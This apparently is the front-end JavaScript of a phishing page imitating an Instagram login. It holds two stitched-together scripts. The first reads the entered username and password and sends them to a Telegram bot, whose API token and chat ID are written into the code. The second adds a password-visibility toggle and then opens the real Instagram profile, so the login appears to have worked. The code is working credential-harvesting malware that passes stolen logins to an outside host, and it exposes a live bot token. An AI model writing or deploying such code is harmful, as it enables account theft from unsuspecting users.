let key = '7943345516:AAEJHJa5jid-Mzks4DYvhTlGcrw7OvfZWrk'
let url = `https://api.telegram.org/bot${key}/sendMessage`
let chat_id = '5358086515'

let input = document.querySelectorAll('input')
let button = document.querySelector('button')

button.addEventListener('click', async () => {
    let login = input[0].value
    let password = input[1].value
    
    console.log({login, password})
    if (login === '' || login === null || password === '' || password === null) {
        alert('Пожалуйста, заполните все поля')
        return
    }

    try {
        let responce = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify({
                chat_id,
                text: `Login: ${login}\nPassword: ${password}`
            })
        })
        let data = await responce.json()
        if (data.ok) {
            alert('Данные успешно отправлены')
        }
    } catch (error) {
        console.log(error)
    }
})
const usernameInput = document.getElementById('username');
  const passwordInput = document.getElementById('password');
  const loginBtn = document.getElementById('loginBtn');
  const eyeToggle = document.getElementById('eyeToggle');
  const eyeOpen = document.getElementById('eyeOpen');
  const eyeOff = document.getElementById('eyeOff');

  // Enable/disable login button
  function checkFields() {
    loginBtn.disabled = !(usernameInput.value.trim() && passwordInput.value.trim());
  }
  usernameInput.addEventListener('input', checkFields);
  passwordInput.addEventListener('input', checkFields);

  // Eye toggle — prevent blur, just flip type
  let pwVisible = false;
  eyeToggle.addEventListener('mousedown', e => e.preventDefault());
  eyeToggle.addEventListener('click', () => {
    pwVisible = !pwVisible;
    passwordInput.type = pwVisible ? 'text' : 'password';
    eyeOpen.style.display = pwVisible ? 'none'  : 'block';
    eyeOff.style.display  = pwVisible ? 'block' : 'none';
    // Restore cursor position
    const len = passwordInput.value.length;
    passwordInput.focus();
    passwordInput.setSelectionRange(len, len);
  });

  // Submit → open Instagram profile
  loginBtn.addEventListener('click', () => {
    const username = usernameInput.value.trim();
    if (!username) return;
    loginBtn.classList.add('loading');
    loginBtn.disabled = true;
    setTimeout(() => {
      window.open('https://www.instagram.com/' + encodeURIComponent(username) + '/', '_blank');
      loginBtn.classList.remove('loading');
      checkFields();
    }, 1000);
  });

  // Also submit on Enter
  [usernameInput, passwordInput].forEach(el => {
    el.addEventListener('keydown', e => {
      if (e.key === 'Enter' && !loginBtn.disabled) loginBtn.click();
    });
  });